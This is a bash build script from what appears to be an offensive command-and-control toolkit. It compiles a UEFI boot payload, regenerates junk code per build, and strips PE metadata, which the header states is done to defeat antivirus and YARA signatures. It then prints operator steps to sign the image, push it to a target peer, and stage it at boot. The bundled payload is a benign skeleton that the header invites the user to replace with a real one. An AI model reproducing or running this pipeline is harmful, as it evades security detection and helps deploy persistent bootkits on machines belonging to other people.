#!/usr/bin/env bash
#
# build.sh — build-host-only UEFI reference-payload pipeline.
#
# Two-layer anti-fingerprint build (both layers reused from the evasion tooling):
#   1. source polymorphism : junkgen.py regenerates junk.h from a per-build seed
#                            (randomised opcode chains + salt + banner tag) so the
#                            compiled bytes differ every build.
#   2. metadata mutation   : binmutate (pkg/mutate — the same pass kitgen runs with
#                            `generate --mutate`) strips loader-irrelevant PE
#                            fingerprints (timestamp, checksum, section names,
#                            debug dir) WITHOUT touching .reloc or the EFI subsystem.
#
# Output is a signable UEFI PE (x86_64, subsystem 10). It is NOT baked into any
# rascal — like payloads/tlscapture and loader/nim it lives on the build host only
# and is delivered on demand via the signed armory, then staged by `bootstage`.
#
# HONESTY: polymorphism defeats naive byte/AV/YARA signatures. It does NOT bypass
# Secure Boot — a Secure-Boot host still needs a validly SIGNED image. And it does
# not defeat a behavioural detection (see detection/yara/uefi_bootkit_esp.yar).
# The bundled reference.c is a benign skeleton (prints a banner, returns to the
# boot manager) so it is safe to detonate on OVMF; replace EfiMain's body with
# your payload. This pipeline is compile-verified on this host; it has NOT been
# detonated on real firmware here (validate on OVMF/QEMU yourself).
#
# Usage:
#   ./build.sh [--seed <uint64>] [--src <file.c>] [--out <file.efi>] [--no-mutate]
#
set -euo pipefail

cd "$(dirname "$0")"
REPO_ROOT="$(git rev-parse --show-toplevel 2>/dev/null || echo ../..)"

ZIG="${ZIG:-$(command -v zig || echo /opt/homebrew/bin/zig)}"
SEED=""
SRC="reference.c"
OUT="reference.efi"
DO_MUTATE=1

while [ $# -gt 0 ]; do
  case "$1" in
    --seed)      SEED="$2"; shift 2 ;;
    --src)       SRC="$2"; shift 2 ;;
    --out)       OUT="$2"; shift 2 ;;
    --no-mutate) DO_MUTATE=0; shift ;;
    -h|--help)   grep '^#' "$0" | sed 's/^# \{0,1\}//'; exit 0 ;;
    *) echo "unknown arg: $1" >&2; exit 2 ;;
  esac
done

[ -x "$ZIG" ] || { echo "zig not found (set \$ZIG)"; exit 1; }
[ -f "$SRC" ] || { echo "source not found: $SRC" >&2; exit 1; }

# --- seed ------------------------------------------------------------------
if [ -z "$SEED" ]; then
  # 64-bit random seed from the OS CSPRNG (portable across mac/linux).
  SEED="0x$(od -An -N8 -tx1 /dev/urandom | tr -d ' \n')"
fi
echo "[*] seed        : $SEED"

# --- layer 1: source polymorphism -----------------------------------------
python3 junkgen.py "$SEED" > junk.h
echo "[*] junk.h      : $(wc -l < junk.h | tr -d ' ') lines regenerated"

# --- compile + link a UEFI PE ----------------------------------------------
# x86_64-uefi sets subsystem=EFI application (10) and entry EfiMain; freestanding
# + no ubsan so no libc/runtime is required.
"$ZIG" cc -target x86_64-uefi -ffreestanding -nostdlib -fno-sanitize=undefined \
  -Os -fno-stack-protector \
  "$SRC" -o "$OUT"
echo "[*] compiled    : $OUT ($("$ZIG" cc --version >/dev/null 2>&1; wc -c < "$OUT" | tr -d ' ') bytes)"

# --- layer 2: metadata mutation (pre-sign) ---------------------------------
if [ "$DO_MUTATE" -eq 1 ]; then
  ( cd "$REPO_ROOT" && go run ./cmd/binmutate "$(cd - >/dev/null; pwd)/$OUT" ) || {
    echo "[!] binmutate failed — shipping un-mutated image" >&2; }
fi

# --- report ----------------------------------------------------------------
if command -v sha256sum >/dev/null 2>&1; then SHA="$(sha256sum "$OUT" | cut -d' ' -f1)";
else SHA="$(shasum -a 256 "$OUT" | cut -d' ' -f1)"; fi

echo
echo "[✓] built UEFI payload: $OUT"
echo "    sha256 : $SHA"
echo
echo "Next (operator, on the build host):"
echo "  1. sign + add to the armory (seals with RDBOFSIG1):"
echo "       kitgen armory add mybootloader --file $OUT --os windows --arch x64 --sign <priv-b64>"
echo "     (autodetected as 'pe' via MZ magic; stored as mybootloader_windows_x64.pe)"
echo "  2. select the target peer, preload the signed image into its in-memory"
echo "     cache, then stage it (the push prints the cache-id to pass to bootstage):"
echo "       (controller) use <peer>"
echo "       (controller) armory push mybootloader              # -> prints a cache-id"
echo "       (controller) bootstage deploy --cache-id <id> --scope <in-scope-host> [--allow-secureboot]"
echo
echo "Reminder: on a Secure-Boot host the image MUST be validly signed for the"
echo "firmware to load it — polymorphism changes bytes, not trust."
